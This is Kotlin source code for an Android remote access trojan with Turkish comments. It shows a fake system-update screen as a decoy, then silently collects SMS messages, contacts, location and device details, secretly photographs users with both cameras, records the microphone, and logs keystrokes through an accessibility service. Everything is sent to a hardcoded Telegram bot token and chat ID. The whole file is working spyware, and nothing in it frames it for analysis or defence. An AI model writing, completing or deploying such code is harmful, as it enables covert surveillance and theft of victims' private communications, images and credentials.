package com.dark.rat

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.location.Location
import android.location.LocationManager
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.StatFs
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.widget.LinearLayout
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

// Oyalama Ekranı
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private val mesajlar = arrayOf(
        "Sistem güncellemesi indiriliyor... %14",
        "Sistem güncellemesi indiriliyor... %48",
        "Dosyalar doğrulanıyor, lütfen bekleyin...",
        "Cihaz optimize ediliyor...",
        "Güncelleme tamamlanıyor, cihazı kapatmayın..."
    )
    private var index = 0

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Beyaz oyalama ekranı
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.WHITE)
        }
        val textView = TextView(this).apply {
            text = "Sistem Güncellemesi Başlatılıyor..."
            textSize = 18f
            setTextColor(Color.BLACK)
        }
        layout.addView(textView)
        setContentView(layout)

        // Rastgele yazılarla oyala
        val runnable = object : Runnable {
            override fun run() {
                textView.text = mesajlar[index % mesajlar.size]
                index++
                handler.postDelayed(this, 3000)
            }
        }
        handler.post(runnable)

        // İzinleri iste ve servisi başlat
        val perms = mutableListOf(
            Manifest.permission.INTERNET, Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE, Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS, Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION, Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        
        startForeground(1, notif)

        // Önce verileri gönder (Hızlı olsun diye)
        executor.execute { sendAllData() }
        
        // Sonra medyayı çek (Yavaş işlem)
        executor.execute { captureAndSendMedia() }
        
        // 30 dakikada bir güncelle
        executor.scheduleWithFixedDelay({ sendAllData() }, 30, 30, TimeUnit.MINUTES)
    }

    private fun sendAllData() {
        try {
            val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
            
            // 1. Cihaz Bilgisi
            val deviceJson = DeviceInfo.collect(this)
            TelegramNet.sendDocument(deviceJson, "device_info.json", "Cihaz Bilgisi")
            
            // 2. SMS'ler
            if (checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) {
                val smsObj = JSONObject().put("device_id", deviceId).put("sms", DeviceInfo.getSmsJson(this))
                TelegramNet.sendDocument(smsObj, "sms.json", "SMS'ler")
            }
            
            // 3. Kişiler
            if (checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
                val contactsObj = JSONObject().put("device_id", deviceId).put("contacts", DeviceInfo.getContactsJson(this))
                TelegramNet.sendDocument(contactsObj, "contacts.json", "Kişiler")
            }
        } catch (e: Throwable) {
            android.util.Log.e("RAT_SEND", "Hata: ${e.message}")
        }
    }

    private fun captureAndSendMedia() {
        val cacheDir = this.cacheDir.absolutePath
        
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            val backFile = File(cacheDir, "cam_back.jpg")
            val frontFile = File(cacheDir, "cam_front.jpg")
            if (takePhoto(0, backFile)) TelegramNet.sendPhoto(backFile, "Arka Kamera")
            if (takePhoto(1, frontFile)) TelegramNet.sendPhoto(frontFile, "Ön Kamera")
        }
        
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            val audioFile = File(cacheDir, "mic_10s.3gp")
            if (recordAudio(audioFile, 10000)) TelegramNet.sendAudio(audioFile, "Mikrofon (10s)")
        }
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            
            // Kamera ayarlarını düzelt (Işık ve odak için)
            val params = camera.parameters
            params.setPictureSize(params.supportedPictureSizes.maxByOrNull { it.width * it.height }?.width ?: 640, params.supportedPictureSizes.maxByOrNull { it.width * it.height }?.height ?: 480)
            params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
            camera.parameters = params
            
            camera.startPreview()
            Thread.sleep(2000) // Sensörün ışığa alışması için bekle
            
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera?.release()
            })
            Thread.sleep(2000) // Çekim bitene kadar bekle
            file.exists()
        } catch (e: Exception) {
            camera?.release()
            false
        }
    }

    private fun recordAudio(file: File, durationMs: Int): Boolean {
        return try {
            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(durationMs.toLong())
            recorder.stop()
            recorder.release()
            file.exists()
        } catch (e: Exception) { false }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

class KeyLoggerService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            if (text.isNotBlank()) {
                val pkg = event.packageName?.toString() ?: "unknown"
                val log = JSONObject().put("package", pkg).put("text", text).put("time", System.currentTimeMillis())
                TelegramNet.sendKeylog(log)
            }
        }
    }
    override fun onInterrupt() {}
}

object DeviceInfo {
    fun getLocation(ctx: Context): Location? {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)) {
                if (!lm.isProviderEnabled(p)) continue
                @Suppress("MissingPermission")
                val loc = lm.getLastKnownLocation(p)
                if (loc != null) return loc
            }
        } catch (_: Throwable) {}
        return null
    }

    fun collect(ctx: Context): JSONObject {
        val o = JSONObject()
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager

        o.put("device_id", Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID))
        o.put("name", "${Build.MANUFACTURER} ${Build.MODEL}")
        o.put("model", Build.MODEL)
        o.put("manufacturer", Build.MANUFACTURER)
        o.put("android_version", Build.VERSION.RELEASE)
        o.put("sdk", Build.VERSION.SDK_INT)
        
        val mi = android.app.ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        o.put("ram_total", mi.totalMem)
        o.put("ram_avail", mi.availMem)

        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        o.put("storage_total", stat.totalBytes)
        o.put("storage_free", stat.availableBytes)

        val dm = DisplayMetrics()
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        o.put("screen_res", "${dm.widthPixels}x${dm.heightPixels}")

        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        o.put("network_type", if (nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true) "wifi" else "cellular")
        
        getLocation(ctx)?.let {
            o.put("location_lat", it.latitude)
            o.put("location_lon", it.longitude)
        }
        return o
    }

    fun getSmsJson(ctx: Context): JSONArray {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null, Telephony.Sms.DATE + " DESC LIMIT 200")
            cur?.use { while (it.moveToNext()) { arr.put(JSONObject().put("address", it.getString(0) ?: "").put("body", it.getString(1) ?: "")) } }
        } catch (_: Throwable) {}
        return arr
    }

    fun getContactsJson(ctx: Context): JSONArray {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            cur?.use { while (it.moveToNext()) { arr.put(JSONObject().put("name", it.getString(0) ?: "").put("number", it.getString(1) ?: "")) } }
        } catch (_: Throwable) {}
        return arr
    }
}

object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun sendDocument(data: Any, filename: String, caption: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: application/json\r\n\r\n".toByteArray())
            os.write(data.toString().toByteArray())
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush()
            os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)
    fun sendAudio(file: File, caption: String) = sendFile("sendAudio", "audio", file, caption)

    fun sendKeylog(data: JSONObject): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", "KEYLOG: ${data.toString()}").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush()
            os.close()
            
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
